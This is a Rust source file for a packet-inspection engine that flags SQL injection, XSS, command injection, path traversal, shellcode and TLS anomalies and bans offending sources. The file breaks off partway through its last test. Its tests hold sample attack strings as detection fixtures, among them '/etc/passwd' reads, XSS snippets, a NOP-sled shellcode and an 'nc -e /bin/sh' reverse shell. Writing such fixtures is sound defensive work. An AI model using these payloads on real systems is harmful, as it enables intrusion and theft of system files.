// Packet-path hardening (audit fix 18): code on this path must not panic —
// a panic is at best a dropped packet (panic_guard) and at worst fail-open —
// so panicking constructs and unchecked indexing are compile errors here.
// Tests are exempt (cfg_attr); arithmetic overflow is covered by the release
// profile's overflow-checks plus the catch boundaries, not by a lint.
#![cfg_attr(
    not(test),
    deny(
        clippy::unwrap_used,
        clippy::expect_used,
        clippy::panic,
        clippy::indexing_slicing,
        clippy::unreachable,
        clippy::todo,
        clippy::unimplemented
    )
)]

use anyhow::{Context, Result};
use etherparse::SlicedPacket;
use nfq::{Queue, Verdict};
use regex::Regex;
use serde::Deserialize;
use std::collections::HashMap;
use std::net::IpAddr;
use std::sync::Arc;
use tokio::sync::mpsc;
use tracing::{debug, error, info, warn};

use crate::config::{DpiConfig, DpiPattern};
use crate::monitor::MonitorEvent;

/// Connection tracking key
#[derive(Debug, Clone, Hash, Eq, PartialEq)]
struct ConnKey {
    src_ip: IpAddr,
    dst_ip: IpAddr,
    src_port: u16,
    dst_port: u16,
}

impl ConnKey {
    /// Direction-independent form: the lower (ip, port) endpoint first. The
    /// bool says whether this packet ran in the normalized direction. Both
    /// directions of a conversation then share one tracker entry, which is
    /// what lets the engine know a flow is two-way (see `ConnState`).
    fn normalized(&self) -> (ConnKey, bool) {
        let a = (self.src_ip, self.src_port);
        let b = (self.dst_ip, self.dst_port);
        if a <= b {
            (self.clone(), true)
        } else {
            (
                ConnKey {
                    src_ip: self.dst_ip,
                    dst_ip: self.src_ip,
                    src_port: self.dst_port,
                    dst_port: self.src_port,
                },
                false,
            )
        }
    }
}

/// Connection state for packet counting
#[derive(Debug)]
struct ConnState {
    // u32, not the config's u8: this counts every packet of a connection for
    // its whole life. As a u8 it wrapped at 256 — silently re-inspecting long
    // flows every 256 packets (the old mid-download false-positive source),
    // and once release gained overflow-checks, panicking instead: containment
    // then dropped every later packet of the flow, killing long transfers.
    packets_seen: u32,
    created_at: std::time::Instant,
    /// Whether packets were seen in the normalized key's direction and in the
    /// reverse one. Both true means the conversation is two-way, so the
    /// sender's address cannot be blindly spoofed: only then may a detection
    /// ban (audit 4.1). A queue that sees one direction only (the input
    /// chain) can therefore drop but never ban.
    fwd_seen: bool,
    bwd_seen: bool,
}

/// Threat detection result
#[derive(Debug, Clone)]
pub struct ThreatMatch {
    pub rule_name: String,
    pub severity: ThreatSeverity,
    pub description: String,
    pub matched_data: String,
}

/// Threat severity levels
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ThreatSeverity {
    Low,
    Medium,
    High,
    Critical,
}

impl std::fmt::Display for ThreatSeverity {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ThreatSeverity::Low => write!(f, "low"),
            ThreatSeverity::Medium => write!(f, "medium"),
            ThreatSeverity::High => write!(f, "high"),
            ThreatSeverity::Critical => write!(f, "critical"),
        }
    }
}

impl From<&str> for ThreatSeverity {
    fn from(s: &str) -> Self {
        match s.to_lowercase().as_str() {
            "low" => ThreatSeverity::Low,
            "medium" => ThreatSeverity::Medium,
            "high" => ThreatSeverity::High,
            "critical" => ThreatSeverity::Critical,
            _ => ThreatSeverity::Medium,
        }
    }
}

/// What kind of payload a rule is meaningful for. Matching every rule against
/// every payload bans legitimate binary transfers: compressed bodies contain
/// `$( ... )` and two-byte cipher-ID sequences by chance.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RuleClass {
    /// Text-protocol patterns (SQLi, XSS, command injection, path traversal,
    /// HTTP anomalies): matched only against mostly-printable payloads.
    Text,
    /// Patterns meaningful in raw bytes (shellcode, user custom patterns):
    /// matched against every payload.
    Binary,
    /// TLS cipher-suite patterns: matched only against the cipher-suite list
    /// of a parsed TLS ClientHello, never against arbitrary payload bytes.
    Tls,
}

/// How a rule's pattern is compiled. Tls-class rules must match raw bytes:
/// cipher IDs like \xc0\x11 contain bytes >= 0x80 that from_utf8_lossy
/// replaces with U+FFFD, so a str regex can never see them.
enum CompiledPattern {
    Text(Regex),
    Bytes(regex::bytes::Regex),
}

/// Compiled detection rule
struct CompiledRule {
    name: String,
    pattern: CompiledPattern,
    severity: ThreatSeverity,
    description: String,
    class: RuleClass,
}

/// Rule categories loaded from external file
#[derive(Debug, Default, Deserialize)]
pub struct DpiRulesFile {
    #[serde(default)]
    pub sqli: Vec<DpiPattern>,
    #[serde(default)]
    pub xss: Vec<DpiPattern>,
    #[serde(default)]
    pub cmdi: Vec<DpiPattern>,
    #[serde(default)]
    pub path_traversal: Vec<DpiPattern>,
    #[serde(default)]
    pub shellcode: Vec<DpiPattern>,
    #[serde(default)]
    pub protocol_anomaly: Vec<DpiPattern>,
    #[serde(default)]
    pub tls_anomaly: Vec<DpiPattern>,
}

/// Deep Packet Inspector
pub struct DpiEngine {
    config: DpiConfig,
    rules: Vec<CompiledRule>,
    conn_tracker: HashMap<ConnKey, ConnState>,
    /// IPs a threat was already reported for, with the time of that report:
    /// every packet of a flow re-matches, so without this one flow produces
    /// a ban event (and intel gather) per packet.
    recently_reported: HashMap<IpAddr, std::time::Instant>,
}

/// Seconds a detected IP is suppressed from repeated threat reports.
const REPORT_SUPPRESS_SECS: u64 = 60;

/// Short loggable form of matched bytes: literal when printable, hex when not.
fn hex_snippet(bytes: &[u8]) -> String {
    if bytes.iter().all(|b| matches!(b, 0x20..=0x7e)) {
        String::from_utf8_lossy(bytes.get(..bytes.len().min(100)).unwrap_or(bytes)).into_owned()
    } else {
        bytes
            .iter()
            .take(50)
            .map(|b| format!("{:02x}", b))
            .collect::<Vec<_>>()
            .join(" ")
    }
}

impl DpiEngine {
    /// Create a new DPI engine
    pub fn new(config: DpiConfig) -> Result<Self> {
        // Load rules from file or embedded defaults
        let rules_file = Self::load_rules(&config)?;

        let mut rules = Vec::new();

        // SQL Injection patterns
        if config.detect_sqli {
            rules.extend(Self::compile_dpi_patterns(&rules_file.sqli, RuleClass::Text)?);
        }

        // XSS patterns
        if config.detect_xss {
            rules.extend(Self::compile_dpi_patterns(&rules_file.xss, RuleClass::Text)?);
        }

        // Command injection patterns
        if config.detect_cmdi {
            rules.extend(Self::compile_dpi_patterns(&rules_file.cmdi, RuleClass::Text)?);
        }

        // Path traversal patterns
        if config.detect_path_traversal {
            rules.extend(Self::compile_dpi_patterns(
                &rules_file.path_traversal,
                RuleClass::Text,
            )?);
        }

        // Shellcode patterns
        if config.detect_shellcode {
            rules.extend(Self::compile_dpi_patterns(
                &rules_file.shellcode,
                RuleClass::Binary,
            )?);
        }

        // Protocol anomaly patterns (HTTP text anomalies + TLS cipher checks)
        if config.detect_protocol_anomaly {
            rules.extend(Self::compile_dpi_patterns(
                &rules_file.protocol_anomaly,
                RuleClass::Text,
            )?);
            rules.extend(Self::compile_dpi_patterns(
                &rules_file.tls_anomaly,
                RuleClass::Tls,
            )?);
        }

        // Custom patterns from config (additional patterns on top of rules file).
        // User-defined, so they run on every payload.
        rules.extend(Self::compile_dpi_patterns(
            &config.custom_patterns,
            RuleClass::Binary,
        )?);

        info!("DPI engine initialized with {} rules", rules.len());

        Ok(Self {
            config,
            rules,
            conn_tracker: HashMap::new(),
            recently_reported: HashMap::new(),
        })
    }

    /// Load rules from external file or embedded defaults
    fn load_rules(config: &DpiConfig) -> Result<DpiRulesFile> {
        if let Some(path) = &config.rules_file {
            // Load from specified external file
            let content = std::fs::read_to_string(path)
                .with_context(|| format!("Failed to read DPI rules file: {}", path.display()))?;
            toml::from_str(&content)
                .with_context(|| format!("Failed to parse DPI rules file: {}", path.display()))
        } else {
            // Use embedded default rules
            Ok(Self::default_rules())
        }
    }

    /// Embedded default rules (compiled into binary)
    // Init-time only, parsing a compile-time constant: a broken embedded rules
    // file must fail loud at startup, never per packet.
    #[allow(clippy::expect_used)]
    fn default_rules() -> DpiRulesFile {
        toml::from_str(include_str!("../data/dpi_rules.toml"))
            .expect("Default DPI rules must be valid TOML")
    }

    /// Compile DpiPattern slice into CompiledRules. Tls- and Binary-class
    /// rules are compiled as byte regexes with Unicode off, so \xNN escapes
    /// match raw bytes (including >= 0x80, which from_utf8_lossy destroys —
    /// a str regex never saw a \x90 NOP sled or a \xc0 cipher ID).
    fn compile_dpi_patterns(patterns: &[DpiPattern], class: RuleClass) -> Result<Vec<CompiledRule>> {
        patterns
            .iter()
            .filter_map(|p| {
                let compiled = match class {
                    RuleClass::Tls | RuleClass::Binary => {
                        regex::bytes::Regex::new(&format!("(?-u:{})", p.pattern))
                            .map(CompiledPattern::Bytes)
                            .map_err(|e| e.to_string())
                    }
                    RuleClass::Text => Regex::new(&p.pattern)
                        .map(CompiledPattern::Text)
                        .map_err(|e| e.to_string()),
                };
                match compiled {
                    Ok(pattern) => Some(Ok(CompiledRule {
                        name: p.name.clone(),
                        pattern,
                        severity: ThreatSeverity::from(p.severity.as_str()),
                        description: p.description.clone(),
                        class,
                    })),
                    Err(e) => {
                        warn!("Failed to compile DPI pattern '{}': {}", p.name, e);
                        None
                    }
                }
            })
            .collect()
    }

    /// Check if a port should be inspected
    fn should_inspect_port(&self, port: u16) -> bool {
        if self.config.excluded_ports.contains(&port) {
            return false;
        }

        if self.config.inspected_ports.is_empty() {
            true
        } else {
            self.config.inspected_ports.contains(&port)
        }
    }

    /// A payload counts as text when at least 90% of its first 512 bytes are
    /// printable ASCII or common whitespace. Compressed or encrypted bodies
    /// fail this, which keeps text-protocol regexes off byte soup where
    /// sequences like `$( ... )` occur by chance.
    fn is_mostly_printable(data: &[u8]) -> bool {
        let sample = data.get(..data.len().min(512)).unwrap_or(data);
        if sample.is_empty() {
            return false;
        }
        let printable = sample
            .iter()
            .filter(|&&b| matches!(b, b'\t' | b'\n' | b'\r' | 0x20..=0x7e))
            .count();
        printable * 100 >= sample.len() * 90
    }

    /// Return the cipher-suite bytes of a TLS ClientHello, or None when the
    /// payload is not one. Cipher-suite IDs are two-byte values: matched
    /// anywhere in a payload they hit nearly all binary data (0x0000 alone),
    /// so they are only meaningful inside the offered-cipher list itself.
    fn tls_client_hello_ciphers(payload: &[u8]) -> Option<&[u8]> {
        // TLS record header: handshake(0x16), version 3.0..3.4
        let [0x16, 0x03, minor, _, _] = *payload.first_chunk::<5>()? else {
            return None;
        };
        if minor > 0x04 {
            return None;
        }
        let hs = payload.get(5..)?;
        // Handshake header: ClientHello(0x01) + 3-byte length
        if hs.first() != Some(&0x01) {
            return None;
        }
        // Body: version(2) random(32) session_id(1+n) cipher_suites(2+m)
        let body = hs.get(4..)?;
        let sid_len = usize::from(*body.get(34)?);
        let cs_off = 35usize.checked_add(sid_len)?;
        let cs_len = usize::from(u16::from_be_bytes(*body.get(cs_off..)?.first_chunk::<2>()?));
        if cs_len == 0 {
            return None;
        }
        let start = cs_off.checked_add(2)?;
        body.get(start..start.checked_add(cs_len)?)
    }

    /// Inspect a packet payload for threats
    pub fn inspect_payload(&self, payload: &[u8]) -> Vec<ThreatMatch> {
        let mut matches = Vec::new();

        // Limit payload size
        let inspect_data = payload
            .get(..self.config.max_payload_bytes)
            .unwrap_or(payload);

        let text_like = Self::is_mostly_printable(inspect_data);
        let tls_ciphers = Self::tls_client_hello_ciphers(inspect_data);

        // Convert to string for regex matching (lossy for binary data)
        let payload_str = String::from_utf8_lossy(inspect_data);

        for rule in &self.rules {
            let matched: Option<String> = match (&rule.pattern, rule.class) {
                (CompiledPattern::Text(re), _) => {
                    if !text_like {
                        continue;
                    }
                    re.find(&payload_str)
                        .map(|m| m.as_str().chars().take(100).collect())
                }
                // TLS cipher rules run only on the raw ClientHello cipher list
                (CompiledPattern::Bytes(re), RuleClass::Tls) => {
                    let Some(ciphers) = tls_ciphers else { continue };
                    re.find(ciphers).map(|m| hex_snippet(m.as_bytes()))
                }
                // Binary rules (shellcode, custom patterns) run on raw bytes
                (CompiledPattern::Bytes(re), _) => {
                    re.find(inspect_data).map(|m| hex_snippet(m.as_bytes()))
                }
            };
            if let Some(matched_data) = matched {
                matches.push(ThreatMatch {
                    rule_name: rule.name.clone(),
                    severity: rule.severity,
                    description: rule.description.clone(),
                    matched_data,
                });
            }
        }

        matches
    }

    /// Process a packet from NFQUEUE
    /// Inspect one packet. The report's bool says whether the conversation
    /// was two-way at detection time: only then may the caller ban the source
    /// (audit 4.1); either way the verdict already handles the packet.
    pub fn process_packet(
        &mut self,
        data: &[u8],
    ) -> (Verdict, Option<(IpAddr, Vec<ThreatMatch>, bool)>) {
        // Test-only trip wire for the panic-containment test below. Compiled
        // out of every non-test build.
        #[cfg(test)]
        if data == b"__crmonban_panic__" {
            panic!("test-injected dpi panic");
        }

        // Parse the packet
        let packet = match SlicedPacket::from_ip(data) {
            Ok(p) => p,
            Err(e) => {
                debug!("Failed to parse packet: {}", e);
                return (Verdict::Accept, None);
            }
        };

        // Extract IP addresses using the new etherparse API
        let (src_ip, dst_ip) = match &packet.net {
            Some(net) => {
                use etherparse::InternetSlice;
                match net {
                    InternetSlice::Ipv4(ipv4) => (
                        IpAddr::V4(ipv4.header().source().into()),
                        IpAddr::V4(ipv4.header().destination().into()),
                    ),
                    InternetSlice::Ipv6(ipv6) => (
                        IpAddr::V6(ipv6.header().source().into()),
                        IpAddr::V6(ipv6.header().destination().into()),
                    ),
                    _ => return (Verdict::Accept, None), // ARP or other
                }
            }
            None => return (Verdict::Accept, None),
        };

        // Extract ports from TCP header
        let (src_port, dst_port, is_rst) = match &packet.transport {
            Some(transport) => {
                use etherparse::TransportSlice;
                match transport {
                    TransportSlice::Tcp(tcp) => {
                        (tcp.source_port(), tcp.destination_port(), tcp.rst())
                    }
                    _ => return (Verdict::Accept, None),
                }
            }
            None => return (Verdict::Accept, None),
        };

        // Check if we should inspect this flow. A response packet carries the
        // service port as its SOURCE port, so both ports must be considered:
        // checking only dst_port makes excluded_ports/inspected_ports silently
        // inapplicable to the return direction.
        let excluded = self.config.excluded_ports.contains(&src_port)
            || self.config.excluded_ports.contains(&dst_port);
        let inspected = self.config.inspected_ports.is_empty()
            || self.config.inspected_ports.contains(&src_port)
            || self.config.inspected_ports.contains(&dst_port);
        if excluded || !inspected {
            return (Verdict::Accept, None);
        }

        // Connection tracking, direction-independent: one entry per
        // conversation with a flag per direction, so packets_seen counts BOTH
        // directions against packets_per_conn.
        let (conn_key, is_forward) = ConnKey {
            src_ip,
            dst_ip,
            src_port,
            dst_port,
        }
        .normalized();

        let conn_state = self.conn_tracker.entry(conn_key.clone()).or_insert(ConnState {
            packets_seen: 0,
            created_at: std::time::Instant::now(),
            fwd_seen: false,
            bwd_seen: false,
        });

        conn_state.packets_seen = conn_state.packets_seen.saturating_add(1);
        // An RST is not evidence of a conversation: a spoofed packet to a
        // closed port reflects one off the victim's server, and counting it
        // would hand a patient spoofer two-way status on its next packet.
        // (A challenge-ACK reflected off an open port is the residual hole;
        // the engine path's handshake-state gate does not share it.)
        if !is_rst {
            if is_forward {
                conn_state.fwd_seen = true;
            } else {
                conn_state.bwd_seen = true;
            }
        }
        let two_way = conn_state.fwd_seen && conn_state.bwd_seen;

        // Only inspect first N packets
        if conn_state.packets_seen > u32::from(self.config.packets_per_conn) {
            // Clean up old connections periodically
            if conn_state.created_at.elapsed().as_secs() > 300 {
                self.conn_tracker.remove(&conn_key);
            }
            return (Verdict::Accept, None);
        }

        // Get payload from transport layer
        let payload = match &packet.transport {
            Some(transport) => {
                use etherparse::TransportSlice;
                match transport {
                    TransportSlice::Tcp(tcp) => tcp.payload(),
                    _ => return (Verdict::Accept, None),
                }
            }
            None => return (Verdict::Accept, None),
        };

        if payload.is_empty() {
            return (Verdict::Accept, None);
        }

        // Inspect the payload
        let threats = self.inspect_payload(payload);

        if threats.is_empty() {
            (Verdict::Accept, None)
        } else {
            let max_severity = threats
                .iter()
                .map(|t| t.severity)
                .max_by_key(|s| match s {
                    ThreatSeverity::Low => 0,
                    ThreatSeverity::Medium => 1,
                    ThreatSeverity::High => 2,
                    ThreatSeverity::Critical => 3,
                })
                .unwrap_or(ThreatSeverity::Low);

            // Determine verdict based on action and severity
            let verdict = match self.config.action.as_str() {
                "drop" => Verdict::Drop,
                "ban" => {
                    if max_severity as u8 >= ThreatSeverity::Medium as u8 {
                        Verdict::Drop
                    } else {
                        Verdict::Accept
                    }
                }
                _ => Verdict::Accept, // "log" - accept but return threats
            };

            // Suppress repeated reports for the same IP: every packet of a
            // flow re-matches, and one flow must produce one ban event, not
            // one per packet. The packet itself is still dropped.
            let now = std::time::Instant::now();
            let suppressed = self
                .recently_reported
                .get(&src_ip)
                .is_some_and(|t| now.duration_since(*t).as_secs() < REPORT_SUPPRESS_SECS);
            if suppressed {
                return (verdict, None);
            }
            self.recently_reported.insert(src_ip, now);

            info!(
                "DPI threat detected from {}: {:?}",
                src_ip,
                threats.iter().map(|t| &t.rule_name).collect::<Vec<_>>()
            );

            (verdict, Some((src_ip, threats, two_way)))
        }
    }

    /// Clean up old connection tracking entries
    pub fn cleanup_connections(&mut self) {
        let now = std::time::Instant::now();
        self.conn_tracker
            .retain(|_, state| now.duration_since(state.created_at).as_secs() < 300);
        self.recently_reported
            .retain(|_, t| now.duration_since(*t).as_secs() < REPORT_SUPPRESS_SECS);
    }
}

/// Extract the cheap facts the malware detector's packet-based analyzers need
/// from one raw IP packet and hand them to its task over the channel. This is a
/// second slice of the same bytes DPI inspects: DPI's own parser only reads TCP
/// and never sees UDP, so port-hopping and DNS detection need their own read.
/// Uses `try_send` so a slow or full consumer never stalls the verdict path —
/// dropping the odd observation is fine for a statistical detector.
fn feed_malware_obs(data: &[u8], tx: &mpsc::Sender<crate::malware_detect::MalwareObs>) {
    use crate::malware_detect::MalwareObs;
    use etherparse::{InternetSlice, TransportSlice};

    let packet = match SlicedPacket::from_ip(data) {
        Ok(p) => p,
        Err(_) => return,
    };
    let src_ip = match &packet.net {
        Some(InternetSlice::Ipv4(ipv4)) => IpAddr::V4(ipv4.header().source().into()),
        Some(InternetSlice::Ipv6(ipv6)) => IpAddr::V6(ipv6.header().source().into()),
        _ => return,
    };
    match &packet.transport {
        // Only connection initiations (SYN without ACK): a client dialing a
        // service port, so server replies to ephemeral ports aren't counted.
        Some(TransportSlice::Tcp(tcp)) if tcp.syn() && !tcp.ack() => {
            let _ = tx.try_send(MalwareObs::PortAccess {
                ip: src_ip,
                port: tcp.destination_port(),
            });
        }
        Some(TransportSlice::Udp(udp)) if udp.destination_port() == 53 => {
            let _ = tx.try_send(MalwareObs::DnsQuery {
                ip: src_ip,
                payload: udp.payload().to_vec(),
            });
        }
        _ => {}
    }
}

/// Run the engine on one packet with panic containment: a panic inside
/// inspection drops THIS packet (fail closed) instead of killing the DPI
/// thread — after which the queue's bypass flag would fail open and nothing
/// would be inspected until restart (audit 4.2). A contained panic poisons
/// the engine mutex; the next packet recovers it through `into_inner`, which
/// this path already used for exactly that case.
fn inspect_contained(
    engine: &std::sync::Mutex<DpiEngine>,
    data: &[u8],
) -> (Verdict, Option<(IpAddr, Vec<ThreatMatch>, bool)>) {
    std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| match engine.lock() {
        Ok(mut engine) => engine.process_packet(data),
        Err(poisoned) => {
            // Recover from poisoned mutex
            let mut engine = poisoned.into_inner();
            engine.process_packet(data)
        }
    }))
    .unwrap_or_else(|_panic| {
        crate::panic_guard::note_contained("dpi");
        (Verdict::Drop, None)
    })
}

pub async fn start_dpi(
    config: DpiConfig,
    event_tx: mpsc::Sender<MonitorEvent>,
    malware_obs_tx: Option<mpsc::Sender<crate::malware_detect::MalwareObs>>,
) -> Result<()> {
    if !config.enabled {
        info!("DPI is disabled");
        return Ok(());
    }

    let base_queue = config.queue_num;
    let ban_time = config.ban_time;

    // Fanout (plan 2.3): one listener per queue of the nft rule's
    // `queue flags bypass to base-(base+N-1)` range, resolved by the same helper
    // that sized the rule. Each shard owns its OWN engine: the kernel's
    // queue-range hash (sorted address pair + protocol) keeps both directions of a
    // connection on one queue, so shard-local conn tracking still sees whole
    // conversations — and the listeners never serialize on a shared mutex.
    let shards = crate::config::effective_fanout(config.queue_count, base_queue);
    if shards > 1 {
        info!(
            "DPI fanout: {} listeners on NFQUEUEs {}-{}",
            shards,
            base_queue,
            base_queue + shards - 1
        );
    }

    for shard in 0..shards {
        let queue_num = base_queue + shard;
        let action = config.action.clone();
        let engine = Arc::new(std::sync::Mutex::new(DpiEngine::new(config.clone())?));
        let malware_obs_tx = malware_obs_tx.clone();

        info!("Starting DPI on NFQUEUE {}", queue_num);

        // Run NFQUEUE processing in a blocking thread
        let engine_clone = engine.clone();
        let event_tx_clone = event_tx.clone();

        tokio::task::spawn_blocking(move || {
        let mut queue = match Queue::open() {
            Ok(q) => q,
            Err(e) => {
                error!("Failed to open NFQUEUE: {}", e);
                return;
            }
        };

        if let Err(e) = queue.bind(queue_num) {
            error!("Failed to bind to NFQUEUE {}: {}", queue_num, e);
            return;
        }

        info!("DPI bound to NFQUEUE {}", queue_num);

        loop {
            match queue.recv() {
                Ok(mut msg) => {
                    let data = msg.get_payload();

                    // Mirror the packet to the malware detector's packet-based
                    // analyzers, if wired. Non-blocking; never affects verdict.
                    if let Some(tx) = &malware_obs_tx {
                        feed_malware_obs(data, tx);
                    }

                    let (verdict, threat_info) = inspect_contained(&engine_clone, data);

                    // Handle detected threats
                    if let Some((src_ip, threats, two_way)) = threat_info {
                        if action == "ban" {
                            let threat_names: Vec<_> =
                                threats.iter().map(|t| t.rule_name.as_str()).collect();
                            if two_way {
                                let reason = format!("DPI: {}", threat_names.join(", "));

                                // Send ban event
                                let _ = event_tx_clone.blocking_send(MonitorEvent::Ban {
                                    ip: src_ip,
                                    service: "dpi".to_string(),
                                    reason,
                                    duration_secs: ban_time,
                                });
                            } else {
                                // Ban gate (audit 4.1): a one-way conversation
                                // means the source may be blindly spoofed — one
                                // crafted packet must not ban an address. The
                                // packet itself is still dropped by the verdict.
                                // (At most one report per source per minute, so
                                // this cannot flood the log.)
                                info!(
                                    "DPI: {} matched {:?} on a one-way flow — dropped, not banned (spoofable source)",
                                    src_ip, threat_names
                                );
                            }
                        }
                    }

                    msg.set_verdict(verdict);
                    if let Err(e) = queue.verdict(msg) {
                        error!("Failed to send verdict: {}", e);
                    }
                }
                Err(e) => {
                    error!("NFQUEUE recv error: {}", e);
                    std::thread::sleep(std::time::Duration::from_millis(100));
                }
            }
        }
    });

        // Cleanup task (per shard: each engine tracks its own connections)
        let engine_cleanup = engine;
        tokio::spawn(async move {
            let mut interval = tokio::time::interval(tokio::time::Duration::from_secs(60));
            loop {
                interval.tick().await;
                match engine_cleanup.lock() {
                    Ok(mut engine) => engine.cleanup_connections(),
                    Err(poisoned) => {
                        // Recover from poisoned mutex
                        let mut engine = poisoned.into_inner();
                        engine.cleanup_connections();
                    }
                }
            }
        });
    }

    Ok(())
}

/// DPI status information
#[derive(Debug, Clone)]
pub struct DpiStatus {
    pub enabled: bool,
    pub queue_num: u16,
    pub rules_loaded: usize,
    pub connections_tracked: usize,
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_panic_in_inspection_drops_packet_and_engine_recovers() {
        let config = DpiConfig {
            enabled: true,
            ..Default::default()
        };
        let engine = std::sync::Mutex::new(DpiEngine::new(config).unwrap());

        // The trip wire in process_packet panics on this payload; the
        // containment boundary must turn that into a DROP verdict for the
        // packet, not an unwinding (or, in release, aborting) DPI thread.
        let (verdict, info) = inspect_contained(&engine, b"__crmonban_panic__");
        assert!(matches!(verdict, Verdict::Drop));
        assert!(info.is_none());

        // The panic poisoned the mutex. The next packet must still be
        // inspected: recovery through into_inner, verdict from the engine.
        let (verdict, info) = inspect_contained(&engine, b"not an ip packet");
        assert!(matches!(verdict, Verdict::Accept));
        assert!(info.is_none());
    }

    #[test]
    fn test_sqli_detection() {
        let config = DpiConfig {
            enabled: true,
            detect_sqli: true,
            ..Default::default()
        };

        let engine = DpiEngine::new(config).unwrap();

        // SQL injection attempts
        let payloads = vec![
            "SELECT * FROM users WHERE id=1 UNION SELECT password FROM admin",
            "admin'-- ",
            "1' OR '1'='1",
            "; DROP TABLE users;",
            "SLEEP(5)",
        ];

        for payload in payloads {
            let matches = engine.inspect_payload(payload.as_bytes());
            assert!(
                !matches.is_empty(),
                "Should detect SQLi in: {}",
                payload
            );
        }
    }

    #[test]
    fn test_xss_detection() {
        let config = DpiConfig {
            enabled: true,
            detect_xss: true,
            ..Default::default()
        };

        let engine = DpiEngine::new(config).unwrap();

        let payloads = vec![
            "<script>alert('xss')</script>",
            "<img onerror=alert(1)>",
            "javascript:alert(1)",
            "<svg onload=alert(1)>",
        ];

        for payload in payloads {
            let matches = engine.inspect_payload(payload.as_bytes());
            assert!(!matches.is_empty(), "Should detect XSS in: {}", payload);
        }
    }

    #[test]
    fn test_cmdi_detection() {
        let config = DpiConfig {
            enabled: true,
            detect_cmdi: true,
            ..Default::default()
        };

        let engine = DpiEngine::new(config).unwrap();

        let payloads = vec![
            "; cat /etc/passwd",
            "| whoami",
            "$(id)",
            "`ls -la`",
        ];

        for payload in payloads {
            let matches = engine.inspect_payload(payload.as_bytes());
            assert!(
                !matches.is_empty(),
                "Should detect command injection in: {}",
                payload
            );
        }
    }

    #[test]
    fn test_path_traversal_detection() {
        let config = DpiConfig {
            enabled: true,
            detect_path_traversal: true,
            ..Default::default()
        };

        let engine = DpiEngine::new(config).unwrap();

        let payloads = vec![
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32",
            "%2e%2e/%2e%2e/etc/passwd",
        ];

        for payload in payloads {
            let matches = engine.inspect_payload(payload.as_bytes());
            assert!(
                !matches.is_empty(),
                "Should detect path traversal in: {}",
                payload
            );
        }
    }

    #[test]
    fn test_clean_payload() {
        let config = DpiConfig::default();
        let engine = DpiEngine::new(config).unwrap();

        let clean = "GET /index.html HTTP/1.1\r\nHost: example.com\r\n\r\n";
        let matches = engine.inspect_payload(clean.as_bytes());
        assert!(matches.is_empty(), "Should not detect threats in clean request");
    }

    #[test]
    fn test_binary_payload_no_false_positive() {
        // Regression: compressed/binary HTTP bodies (e.g. apt downloading .deb
        // packages) contain "$( ... )" and two-byte cipher-ID sequences by
        // chance; these banned the Debian CDN mid-transfer.
        let config = DpiConfig {
            enabled: true,
            detect_sqli: true,
            detect_xss: true,
            detect_cmdi: true,
            detect_path_traversal: true,
            detect_shellcode: true,
            detect_protocol_anomaly: true,
            ..Default::default()
        };
        let engine = DpiEngine::new(config).unwrap();

        let mut payload: Vec<u8> = (0u8..=255).cycle().take(1024).collect();
        payload.extend_from_slice(b"$(J8!)");
        payload.extend_from_slice(&[0x00, 0x00, 0x00, 0x18, 0xc0, 0x11]);
        // bare x86 opcodes and "%7n" occur by chance in compressed data: they
        // banned Fastly CDN IPs serving crates.io and rules.emergingthreats.net
        payload.extend_from_slice(&[0x0f, 0x05, 0xcd, 0x80, 0xff, 0xe4]);
        payload.extend_from_slice(b"%7n");

        let matches = engine.inspect_payload(&payload);
        assert!(
            matches.is_empty(),
            "binary payload must not match text/TLS/opcode rules: {:?}",
            matches.iter().map(|m| &m.rule_name).collect::<Vec<_>>()
        );
    }

    #[test]
    fn test_shellcode_detected_behind_nop_sled() {
        let config = DpiConfig {
            enabled: true,
            detect_sqli: false,
            detect_xss: false,
            detect_cmdi: false,
            detect_path_traversal: false,
            detect_shellcode: true,
            detect_protocol_anomaly: false,
            ..Default::default()
        };
        let engine = DpiEngine::new(config).unwrap();

        // NOP sled straight into a syscall: real injected-payload shape
        let mut payload = vec![0x41u8; 64];
        payload.extend_from_slice(&[0x90; 16]);
        payload.extend_from_slice(&[0x31, 0xc0, 0x0f, 0x05]); // xor eax,eax; syscall
        let matches = engine.inspect_payload(&payload);
        assert!(
            matches.iter().any(|m| m.rule_name == "shellcode_x86_common"),
            "NOP sled + syscall should be detected: {:?}",
            matches.iter().map(|m| &m.rule_name).collect::<Vec<_>>()
        );
        assert!(
            matches.iter().any(|m| m.rule_name == "shellcode_nop_sled"),
            "raw \\x90 NOP sled should be detected (dead before byte regexes): {:?}",
            matches.iter().map(|m| &m.rule_name).collect::<Vec<_>>()
        );
    }

    #[test]
    fn test_reverse_shell_rule_needs_word_boundaries() {
        let config = DpiConfig {
            enabled: true,
            detect_sqli: false,
            detect_xss: false,
            detect_cmdi: true,
            detect_path_traversal: false,
            detect_shellcode: false,
            detect_protocol_anomaly: false,
            ..Default::default()
        };
        let engine = DpiEngine::new(config).unwrap();

        // Ordinary intel-API JSON: "sh" inside words plus a later "exec" banned
        // ip-api.com before word boundaries were added
        let json = br#"{"status":"success","isp":"Sharktech","org":"Fresh exec systems LLC","query":"1.2.3.4"}"#;
        let matches = engine.inspect_payload(json);
        assert!(
            matches.iter().all(|m| m.rule_name != "cmdi_reverse_shell"),
            "plain JSON must not look like a reverse shell: {:?}",
            matches.iter().map(|m| &m.rule_name).collect::<Vec<_>>()
        );

        // A real reverse-shell invocation must still match
        let attack = b"GET /?c=nc -e /bin/sh 10.0.0.1 4444 HTTP/1.1\r\n";
        let matches = engine.inspect_payload(attack);
        assert!(
            matches.iter().any(|m| m.rule_name == "cmdi_reverse_shell"),
            "nc -e reverse shell should be detected: {:?}",
            matches.iter().map(|m| &m.rule_name).collect::<Vec<_>>()
        );
    }

    #[test]
    fn test_custom_pattern_still_matches_as_bytes() {
        let config = DpiConfig {
            enabled: true,
            detect_sqli: false,
            detect_xss: false,
            detect_cmdi: false,
            detect_path_traversal: false,
            detect_shellcode: false,
            detect_protocol_anomaly: false,
            custom_patterns: vec![DpiPattern {
                name: "exfil-test".to_string(),
                pattern: "EXFILTEST-[0-9]+".to_string(),
                severity: "critical".to_string(),
                description: "Lab exfiltration marker".to_string(),
            }],
            ..Default::default()
        };
        let engine = DpiEngine::new(config).unwrap();

        let matches = engine.inspect_payload(b"stolen data EXFILTEST-12345 end");
